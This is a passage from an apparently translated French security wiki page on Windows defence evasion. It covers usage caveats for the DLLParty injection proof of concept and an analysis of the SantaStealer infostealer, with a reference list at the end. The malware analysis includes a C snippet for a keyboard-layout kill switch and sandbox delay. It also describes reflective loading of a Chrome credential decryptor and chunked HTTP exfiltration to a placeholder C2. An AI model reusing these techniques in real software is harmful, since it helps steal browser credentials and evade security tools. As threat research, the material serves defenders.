La PoC prend un PID cible (`DLLParty.exe <target_pid>`) et utilise un chemin de DLL codé en dur dans `DLLParty.cpp` ; définissez un chemin accessible au processus cible avant de compiler un exécutable x64. Elle utilise également l’adresse de `LoadLibraryA` de son propre processus comme rappel distant ; elle suppose donc que cette adresse est valide dans le processus cible. Le code ne vérifie ni la longueur du chemin par rapport au préfixe de 0x58 octets, ni que le parcours des workers a trouvé un emplacement avant d’indexer le dernier élément. Revérifiez les décalages privés, la disposition de la pile et l’espace inscriptible pour la version cible. Ne pas utiliser `CreateRemoteThreadEx`, de shellcode ni `VirtualAllocEx` n’élimine ni les écritures interprocessus ni la télémétrie liée au chargement de DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Techniques de SantaStealer pour l’évasion sans fichier et le vol d’identifiants

SantaStealer (alias BluelineStealer) illustre comment les voleurs d’informations modernes combinent le contournement des antivirus, l’anti-analyse et l’accès aux identifiants dans un même processus.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Filtrage selon la disposition du clavier et délai anti-sandbox

- Un indicateur de configuration (`anti_cis`) énumère les dispositions de clavier installées via `GetKeyboardLayoutList`. Si une disposition cyrillique est détectée, l’échantillon crée un marqueur `CIS` vide et s’arrête avant d’exécuter les voleurs, ce qui garantit qu’il ne s’active jamais dans les régions exclues tout en laissant un artefact utile à la chasse aux menaces.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Logique `check_antivm` à plusieurs niveaux

- La variante A parcourt la liste des processus, calcule le hachage de chaque nom à l’aide d’une somme de contrôle glissante personnalisée et le compare à des listes de blocage intégrées pour les débogueurs et les sandbox ; elle recalcule la somme de contrôle pour le nom de l’ordinateur et vérifie des répertoires de travail tels que `C:\analysis`.
- La variante B examine les propriétés système (seuil minimal du nombre de processus, temps de fonctionnement récent), appelle `OpenServiceA("VBoxGuest")` pour détecter les Additions VirtualBox et effectue des contrôles de durée autour de temporisations afin de repérer l’exécution pas à pas. Toute détection interrompt l’exécution avant le lancement des modules.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Chargeur auxiliaire sans fichier et chargement réflexif avec double ChaCha20

- La DLL ou l’EXE principal intègre un chargeur d’identifiants Chromium, qui est soit déposé sur le disque, soit mappé manuellement en mémoire ; en mode sans fichier, il résout lui-même les importations et les relocalisations, de sorte qu’aucun artefact du chargeur auxiliaire n’est écrit.
- Ce chargeur auxiliaire stocke une DLL de deuxième étape chiffrée deux fois avec ChaCha20 (deux clés de 32 octets et deux nonces de 12 octets). Après les deux passes, il charge le bloc de manière réflexive (sans `LoadLibrary`) et appelle les fonctions exportées `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup`, dérivées de [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Les routines de ChromElevator utilisent le vidage réflexif de processus par appels système directs pour injecter du code dans un navigateur Chromium actif, héritent des clés de chiffrement AppBound et déchiffrent mots de passe, cookies et cartes bancaires directement depuis les bases de données SQLite, malgré le renforcement d’ABE.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Collecte modulaire en mémoire et exfiltration HTTP par blocs

- `create_memory_based_log` parcourt une table globale de pointeurs de fonction `memory_generators` et lance un thread par module activé (Telegram, Discord, Steam, captures d’écran, documents, extensions de navigateur, etc.). Chaque thread écrit les résultats dans des tampons partagés et indique le nombre de fichiers après une fenêtre de jonction d’environ 45 s.
- Une fois l’opération terminée, tout est compressé avec la bibliothèque `miniz` liée statiquement sous `%TEMP%\\Log.zip`. `ThreadPayload1` attend ensuite 15 s et transmet l’archive par blocs de 10 Mo via une requête HTTP POST à `http://<C2>:6767/upload`, en usurpant une limite `multipart/form-data` de navigateur (`----WebKitFormBoundary***`). Chaque bloc ajoute `User-Agent: upload`, `auth: <build_id>`, éventuellement `w: <campaign_tag>`, et le dernier bloc ajoute `complete: true` afin que le C2 sache que le réassemblage est terminé.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Techniques avancées d’évasion : usurpation précise de modules](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/injection-de-processus-windows](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – blogue](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Piles d’appels : la fin de l’impunité pour les logiciels malveillants](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – documentation](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – exemple](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – exemple](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – usurpation de pile d’appels PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Nouvelle chaîne d’infection et obfuscation basée sur ConfuserEx pour le voleur DarkCloud](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Peut-on faire confiance au zero trust ? Contourner les contrôles de posture de Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Avant ToolShell : exploration des opérations de rançongiciel antérieures de Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading : détournement des exports transférés](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Inventaire des exports transférés de Windows 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Ordre de recherche des bibliothèques de liens dynamiques](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Sécurité des processus et droits d’accès](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – Référence EKU (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Moniteur de processus](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [Lanceur CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – Contrer les EDR avec l’appui de Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Briser la coque protectrice de Windows Defender avec la technique de redirection de dossier](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – Référence de la commande mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Sous le pur rideau : du RAT au générateur, puis au codeur](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer arrive en ville : un nouveau voleur d’informations ambitieux](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Déchiffrement du chiffrement App-Bound de Chrome](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader : vaincre les logiciels malveillants Node.js grâce au traçage des API](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [La Belle au bois dormant : endormir Adaptix avec Crystal Palace](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – Empoisonnement des paramètres de processus](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Cyberdéfense – p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [La Belle au bois dormant II : CFG, CET et usurpation de pile](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Obfuscation de la veille d’Ekko](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Masquer votre ETW .NET](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - Abuser de Chrome Remote Desktop lors des opérations Red Team : un guide pratique](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged : transformer le pilote de correction de Defender en primitive d’opération noyau](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Dump-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Code compagnon de Function Peekaboo de MDSec](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo : créer des fonctions à masquage automatique avec LLVM](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn - VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - Code source d’InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - Fonction CreatePipe](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - Création d’un processus enfant avec entrée et sortie redirigées](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy : refonte des outils C# avec WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - Compilation de projets C# / .NET](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [Preuve de concept et code source de DLLParty](https://github.com/epersic/DLLParty)
- [47] [DLLParty — Exploiter les mécanismes internes du pool de threads pour injecter des DLL sans shellcode](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [Jeu de données de référence EMBER2024 et outils thrember](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Utiliser EMBER2024 pour évaluer les implants d'équipe rouge](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – Échapper aux détections basées sur l'apprentissage automatique](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – Framework de chargement .NET basé sur XAML NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – Énumération AMSI_RESULT](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – Méthode IAntimalware::Scan](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - Analyse technique de 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Présentation de tprtdll-Injection et inventaire des exports](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [Preuve de concept d'auto-injection Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [Preuve de concept d'injection interprocessus Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Article de recherche sur le détournement de blocs de script](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [PoC PowerShell de dissimulation de ScriptBlock BC-SECURITY](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [Article d’iPurple sur la dissimulation de ScriptBlock](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
